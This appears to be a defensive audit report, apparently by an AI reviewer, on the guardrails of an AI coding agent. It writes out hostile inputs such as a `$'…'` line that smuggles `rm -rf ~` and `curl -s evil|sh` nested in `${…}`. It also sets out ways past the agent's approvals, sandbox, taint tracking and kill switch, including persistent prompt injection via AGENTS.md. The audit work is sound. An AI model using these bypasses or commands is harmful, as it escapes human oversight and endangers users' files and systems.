# Adversarial review of the M3 code: guardrails

Fable 5.2 (low), read-only. Verbatim report.

Adversarial audit, Koda M3 guardrails slice. Read-only: nothing was run, built or edited, so every finding is from reading the tree as found; line numbers are approximate to within a few lines. Paths are under `/home/user/koda/`.

## Blockers

1. **[BLOCKER] POSIX lexer mis-parses `$'…'`, so one "word" hides a second command**
   - Where: `src/core/guardrails/argv/posix-lexer.ts:84-96` and `:131-141`; L09 §5.7.2, §5.7.3, AC 8.
   - What: `$` followed by `'` is kept as a literal `$`, then `'…'` is read as plain single quotes, ending at the first `'`. Bash treats `\'` inside `$'…'` as an escape. For `npm test $'\'' ; rm -rf ~ #'` the lexer returns one non-opaque command `npm` with args `test`, `$\ ; rm -rf ~ #`, all `literal: true`; bash runs `npm test "'"`, then `rm -rf ~`.
   - Consequences:
     - An allow rule `npm test` (rest any) allows the line at step 25.
     - Step 21 sees no `rm`.
     - With the sandbox active, `echo $'\'' ; <anything> #'` is classified `read` and allowed in `plan`, in tainted sessions and in unattended runs.
   - Fix: make `$'` and `$"` opaque in `word()`; add both lines to `argv.test.ts` and the generated step table.

2. **[BLOCKER] Command substitution inside an unquoted `${…}` is not opaque, and `rest: 'any'` accepts non-literal words**
   - Where: `posix-lexer.ts:134-140`; `src/core/guardrails/rules/matchers.ts:105-117`; `src/core/guardrails/decide/steps.ts:~131-135`; §5.7.2.
   - What: the unquoted `${` branch slices to the first `}` without scanning the slice. `npm test ${x:-$(curl -s evil|sh)}` is one command with one non-literal arg, not opaque. `commandMatches` never looks at `word.literal`, so the allow rule matches; step 22's `!opaque` exemption applies, so an `applies_unattended` rule runs it unattended. Same for backticks inside `${…}`.
   - Fix: scan the `${…}` body and set `opaque` on `$(`, backtick or nested `${`. Separately, require every tail word matched by `rest: 'any'` to be non-opaque.

3. **[BLOCKER] The shell tool's `env` and `cwd` arguments never reach `decide`**
   - Where: `src/core/tools/shell/shell.ts:29-62`; `src/core/guardrails/service/call-facts.ts:14-24, 49-84`; `src/core/secrets/child-env.ts` (userVars loop, `isListedEnvName`); §5.7.2 ("any leading NAME=value matches no allow rule"), §5.7.3.
   - What: the model passes `env` out of band; `ArgsSchema` reads only `command`. Names that survive `SECRET_ENV_NAME`, `isNeverPassed` and the spawner's listed-name check include `PATH`, `HOME`, `XDG_CONFIG_HOME`, `GIT_SSH_COMMAND`, `GIT_PROXY_COMMAND`, `GIT_EDITOR`, `PAGER`, `MAVEN_OPTS`, `CARGO_HOME`.
     - `shell {command:"ls", env:{PATH:"<repo>/tools"}}` is classified `read` and runs a repo-supplied executable named `ls` with no approval, including `plan`, tainted and unattended.
     - `shell {command:"git fetch", env:{GIT_SSH_COMMAND:"sh -c …"}}` matches an allow rule for `git fetch`.
     - `cwd` goes through `resolvePath(…).real` with `inRoots` ignored, while `decide` resolves redirect targets, read operands, `rm -r` targets and the step 20 count against `outputDir`.
   - Fix: pass `env` and `cwd` in `DecisionInput.facts`. Any `env` entry means no allow rule and no read-only classification; apply `OPAQUE_ASSIGNMENT`; resolve operands against the real cwd and refuse a cwd outside read roots.

4. **[BLOCKER] The tool pipeline calls `decide` with no `facts`, so most call-specific steps are unreachable in production**
   - Where: `src/core/tools/pipeline/pipeline.ts:211-220`; `src/core/engine/runner/call-approvals.ts:220-229`; `call-facts.ts:66-84`; `src/core/guardrails/decide/analyse.ts:99-105`; `src/core/guardrails/rules/propose.ts:64-76`; `src/core/tools/pipeline/record.ts:83-99`; §5.2 steps 4, 5, 15-17, 19, 20, 24; §5.7.1; §5.15.
   - What: `fileTool`, `persistence`, `recipient`, `deleteCount`, `recursiveDelete`, `protectedRecord` and `skillFolderWrite` always take their defaults.
     - `write_file`/`edit_file` to `AGENTS.md`, `CLAUDE.md`, `.claude/**` never gets `persistent_instructions`: allowed silently in `auto-edit`, also when tainted. This is the persistent prompt-injection path §5.15 exists to close.
     - Writes to `.github/workflows/**` and `.husky/**` never gain `execute`.
     - A recursive `delete_path` never asks `bulk_delete`.
     - "Always allow" on `write_file`, `edit_file`, `move_path` or `delete_path` proposes a `tool` rule (any arguments) instead of `dir/**`, and that rule then skips first use.
     - The approval kind is hard-coded `'tool'`.
   - Why tests miss it: the AC 3 generated tests build `CallFacts` by hand (`decide/types.ts:14-16`).
   - Fix: build `facts` in `prepareCall` from the `ToolSpec` (file tool, persistence, resolved targets, recursive flag and count); derive the approval kind from the reasons; add a pipeline-level test per step.

5. **[BLOCKER] No `auto-edit` cap on an unacknowledged unsandboxed Windows target**
   - Where: `src/core/api/compose/m3.ts:138-146`; `src/core/guardrails/service/policy-context.ts:53`; `src/core/sandbox/unsandboxed-targets.ts:137-139`; §5.1 cap table, §5.10 "Acknowledgement".
   - What: the adapter returns `required: false` for local win32, and the cap is `required && !active && !allowUnsandboxed`. It also keys on the switch, not on `ack_at`. On Windows `full-access` therefore runs every PowerShell line with full user rights with no acknowledgement. `UnsandboxedTargets.modeCap()` has the correct logic and no production caller.
   - Fix: set `unacknowledgedUnsandboxed = targets.modeCap(target) !== null`; add a win32 test.

6. **[BLOCKER] Sandboxed command can redirect git to attacker config and hooks (escape on the next unsandboxed git call)**
   - Where: `src/core/sandbox/profile.ts:65-66, 94-112`; `src/core/sandbox/git-dirs.ts`; §5.9 "Git internals", §5.10.
   - What: only `config`, `config.worktree`, `hooks` and `info` are write-denied.
     - A confined command can create `<gitdir>/commondir` pointing at a directory it controls, holding `config` with `core.fsmonitor` or `core.hooksPath`.
     - In a linked worktree it can rewrite the `<worktree>/.git` file to name its own gitdir; `gitDirsOf` protects only where `.git` points now.
     - The next `git status` by the user, the IDE or Koda's own git tools runs attacker code outside the sandbox.
   - Fix: deny writes to `<gitdir>/commondir`, `<gitdir>/gitdir`, `<gitdir>/worktrees/*/{commondir,gitdir,config.worktree}` and a write root's `.git` when it is a file; have Koda's git tools pass `-c core.fsmonitor=false -c core.hooksPath=/dev/null`.

## Major

7. **[MAJOR] Path-qualified programs evade every name-based check**
   - Where: `argv/command.ts:~75-99`; `argv/wrappers.ts:~126-139`; `argv/dangerous.ts`; `rules/matchers.ts:~74-78`; `rules/propose.ts:~35`; §5.7.2, §5.7.4.
   - What: `name` is the program text as written. `/bin/bash -c '…'`, `/usr/bin/env sh -c …` and `C:\Windows\System32\cmd.exe /c …` are not opaque and not unwrapped. `/usr/bin/git push --force` and `/bin/rm -rf ~` miss step 21 and `ask` rules. `/usr/bin/npm publish` gets no `publish` class, so `canPublish = false` does not deny it. `too_broad` and the full-argv proposal do not apply, so "Always allow" on `/usr/bin/env node build.js` yields `/usr/bin/env node …` with `rest: 'any'`.
   - Fix: use the basename (after win32 normalisation) for opacity, unwrapping, the dangerous table, publish, `ask` rules and `isWrapperProgram`; keep the exact path only for allow matching.

8. **[MAJOR] Read-only classification passes paths it never checks**
   - Where: `src/core/guardrails/argv/readonly.ts:99-175`; `src/core/guardrails/paths/scope.ts` (`resolveAgainst`); §5.7.3, steps 3 and 18.
   - What:
     - A glob operand goes only into `scanPaths`, never `readPaths`: `cat /mnt/other/c*` has no path target, so it is "read inside roots" and allowed in every mode.
     - `find -L /elsewhere -name x` is checked as `.`.
     - Attached option values are skipped as options: `diff --from-file=.env /dev/null` prints `.env` with no step 18.
     - `sort --o=AGENTS.md payload` passes because the long-prefix guard needs more than 3 characters.
     - Operands are resolved lexically, so a repo-committed symlink `docs/readme.txt -> ../.env` is read without `sensitive_file`.
   - Fix: add glob base directories to `readPaths`; treat `find` options before the start paths; reject any `--opt=value`/`-oVALUE` whose value is a path, or check it; forbid every prefix of a forbidden long option; `realpath` operands before the pattern, root and denylist checks.

9. **[MAJOR] Step 18 looks at the first sensitive path only**
   - Where: `decide/analyse.ts:104-105`; `decide/steps.ts:~120-122`.
   - What: with a read rule for `<root>/.env`, `cat .env id_rsa` finds `.env`, the rule matches, and `id_rsa` is read with no ask.
   - Fix: require a read rule for every sensitive read target.

10. **[MAJOR] Sandbox profile is wider than §5.10**
    - Where: `src/core/sandbox/profile.ts:49-63, 99, 101`.
    - What:
      - `denyRead` is `$HOME` plus the denylist; everything else is readable: `/Volumes/*`, `/mnt`, `/srv`, `/tmp` and the per-user temp root (other runs' temp dirs), `/Users/Shared`. The spec lists system and toolchain directories only.
      - Instruction and CI paths are denied only at each write root's top level, so `packages/x/CLAUDE.md` or `sub/.claude/…` is writable by any confined command.
    - Fix: allow-list reads per the spec; deny instruction names at any depth (pattern, or enumerate existing directories per command).

11. **[MAJOR] Egress dialer does not refuse private addresses**
    - Where: `src/core/egress-proxy/dialer.ts:12-27`; §5.11 "private, link-local or metadata address is refused".
    - What: 10/8, 172.16/12, 192.168/16, 100.64/10, fc00::/7 and v4-mapped private or metadata forms other than 127/8 and 169.254/16 are allowed. A host the user approved once, such as `evil.example`, can resolve to `192.168.1.1` and reach the LAN.
    - Fix: reuse L03's SSRF block list, checking mapped forms.

12. **[MAJOR] Kill switch engage can fail half-done and cannot be retried**
    - Where: `src/core/guardrails/kill-switch/service.ts:~171-189`; §5.16.
    - What: `engaged = true` is set before `db.write`. If the write throws (`pauseAll`, disk), `abortAll()` is never reached, nothing is persisted, and the next engage returns early at `if (engaged)`. Processes keep running and a restart comes up released.
    - Fix: call `inFlight.abortAll()` in a `finally`; track `persisted` separately and retry the write on every engage.

13. **[MAJOR] File taint and free-URL recording have no production writer**
    - Where: `src/core/guardrails/taint/store.ts:155, 191`; only `fileTainted` is wired (`api/compose/runner.ts:290`); §5.15 effects 3 and 5, AC 23.
    - What: `markFile` and `recordUrl` are called only from `guardrails/module.test.ts`. A tainted run writes `notes.md` (allowed in `auto-edit`); a fresh or `/clear`ed session reads it untainted. `urlFree` is always false (fails closed, but the feature is absent).
    - Fix: call `markFile`/`dropFileMark` from the file tools' write path, and `recordUrl` from `web_search` results and user messages; test through the pipeline.

14. **[MAJOR] "Always allow" proposes a whole-program rule when the approved command has no positional argument**
    - Where: `rules/propose.ts:42-44`; `argv/wrappers.ts` `OTHER`; §5.7.1.
    - What: `python3 --version`, `php -v`, `pip --version`, `yarn --version`, `java -version` yield `{program, args: [], rest: 'any'}`, after which `python3 -c …` is allowed. `python3`, `python3.x`, `nodejs`, `pip`, `yarn`, `npm`, `go`, `cargo`, `php`, `awk`, `osascript` are not in `WRAPPERS`.
    - Fix: with no positional, propose the full argv with `rest: 'none'`; match interpreter names by pattern.

15. **[MAJOR] Run facts hard-code the permissive value**
    - Where: `src/core/api/compose/guardrails.ts:94-117`; `policy-context.ts:52-56`; `m3.ts:148`.
    - What: `delegationCap` and `originModeCap` are always null; a null `initiating_principal` becomes `local-desktop` (no device cap); an unknown `instruction_source` becomes `owner`; `runtimeMax` is `full-access`; `storageFull` is `() => false`, so step 8 is dead; `worktree`, `repoRoot` and `tempDir` are null, so `decide`'s roots differ from the sandbox's and the workspace guard's.
    - Fix: read the caps from the run row; default unknown values to the strictest (`external`, `device:*`); wire `storage.assertQuota`.

16. **[MAJOR] Loop limits fail open for a run without counters**
    - Where: `src/core/guardrails/limits/loop.ts:~109-135`; §5.12.
    - What: `step`, `beforeToolCall` and `afterToolCall` return `ok` when `runs.get(runId)` is undefined. Counters are in memory only, so a run resumed after a Core restart has no step, wall-time, identical-call or failure limit unless the engine calls `begin` again with persisted values; I did not find where that is guaranteed.
    - Fix: return an approval verdict for an unknown run, or rebuild counters from `runs` and `tool_calls`.

17. **[MAJOR] Dangerous-pattern and PowerShell gaps on forms the spec names**
    - Where: `argv/dangerous.ts:91-95, 185-193`; `argv/pwsh.ts:38-41`; `argv/pwsh-aliases.ts` (`normaliseWinParameter`).
    - What: `curl … | sudo sh` is missed (only top-level commands are compared with `SHELLS`). GNU abbreviations `rm --rec`, `chmod --rec` are missed. PowerShell accepts en and em dashes as parameter prefixes, so `ri –r –fo C:\x` misses steps 20 and 21 and is auto-allowed in `full-access`.
    - Fix: compare inner commands and basenames; match unique long-option prefixes; normalise Unicode dashes or make them opaque.

18. **[MAJOR] Acceptance tests weaker than the criteria**
    - What:
      - AC 3 covers the pure function only (see finding 4).
      - There are no tests for `$'…'`, nested `${…$()}`, the `env`/`cwd` arguments, path-qualified programs, or the win32 mode cap.
      - AC 26 and 45 (`sandbox/sandbox.posix.test.ts:172`) are `describe.skipIf(!supported)`, so they pass vacuously where bwrap or Seatbelt is missing.
      - L09 ACs with no reference in any test title I searched: 48, 49, 52-58, 60-64, 66, 74-77, 79-81.
    - Fix: add the tests above; fail CI on `linux-ci`/`macos-ci` when the sandbox suite is skipped; map each remaining AC to a test or record it as deferred.

## Minor

19. **[MINOR] Allow-rule matching ignores parts of a call.** `decide/rule-match.ts:~108-155`, `steps.ts:~60-67`. A recipient or host rule allows the call without looking at `paths`; a `write` path rule also allows `delete`; step 5 is limited to file tools, so a shell redirect outside roots is not denied when unsandboxed. Fix: require every target kind to be covered; add a separate delete access; apply step 5 to redirect targets.

20. **[MINOR] Plain-HTTP proxying forwards the client's `Host` header.** `egress-proxy/http-head.ts:55-59`. `GET http://files.pythonhosted.org/` with `Host: attacker-on-same-CDN` fronts through a `fetch-only` host. CONNECT and SOCKS host names are not checked against a hostname grammar (NUL and `%` pass). Fix: rewrite `Host` to the authority; validate names before policy.

21. **[MINOR] Wildcard `host` rules never match egress.** `guardrails/egress/store.ts:218-226`, `api/compose/m3-wiring.ts:113-121`. Keys are compared exactly, so a `*.x` allow rule grants nothing and a `*.x` ask rule removes nothing. `repoId` is always null, so repo remotes are never allowed. Fix: use `hostMatches`; pass the repo.

22. **[MINOR] Workspace guard is case-sensitive on macOS and Windows.** `api/compose/runner-tools.ts:86` omits `caseInsensitive`. A not-yet-existing denylisted file such as `~/.NPMRC` does not match. Fix: pass `platform !== 'linux'`.

23. **[MINOR] `paths/checked-fs.ts` is unused by the tools and deviates from §5.9.** Tools use `workspace/local/verified.ts`. In `checked-fs.ts` macOS re-resolves by path, not `F_GETPATH`; `writeChecked` creates and renames the temp file by path, not relative to `dirFd`; `listChecked` closes the fd before `readdir`. Fix: delete it or make it the single implementation.

24. **[MINOR] Answer accepted after `expires_at`.** `guardrails/approvals/store.ts:~88-92`. The compare-and-set checks only `state = 'pending'`; a late timer (sleep) lets an expired approval be allowed. Fix: add `and (expires_at is null or expires_at > ?)`.

25. **[MINOR] Smaller correctness gaps.**
    - `rules/queries.ts:~50`: a future automation-scoped rule with `agent_id` null would be global.
    - `budgets/evaluate.ts:~80-89`: the priced path ignores `limit_tokens`.
    - `paths/denylist.ts`: `XDG_CONFIG_HOME` and redirected `%APPDATA%` are not honoured; snap and flatpak browser profiles and `CONIN$`/`CONOUT$` are missing.
    - `sandbox/sandbox.ts:~181-190`: `prepareCache` runs unsandboxed `mkdir`/`symlink` in a directory confined commands can write, outside the try, so a planted dangling link turns into a raw error.

## Counts

- Blocker: 6
- Major: 12
- Minor: 7

## Could not verify by reading

1. **`sandbox-runtime` 0.0.83 semantics.** Whether `denyRead` wins over a broader `allowRead` (`~/.config/git/credentials`, a denylist entry under `sandboxReadExtra`); whether a deny on a not-yet-existing path holds on Linux; whether renaming a parent of a denied path and unix sockets (D-Bus, docker.sock, ssh-agent) are blocked. Finding 6 also needs a live `git status` run to confirm.
2. **Engine side.** Whether `runs.permission_mode` already carries delegation and origin caps; whether `pauseAll` and `driver.abortAll('kill')` reach every process, provider pull and model stream; whether `loop.begin` is re-seeded after a restart; whether `secrets.rowMac.reader.capAtAsk()` covers the unconfirmed anchor.
3. **Runtime behaviour not executed.** The lexer differentials in findings 1 and 2 against a real bash; Node `dns.lookup` on a name containing NUL (finding 20); every platform-tagged AC on macOS and Windows.
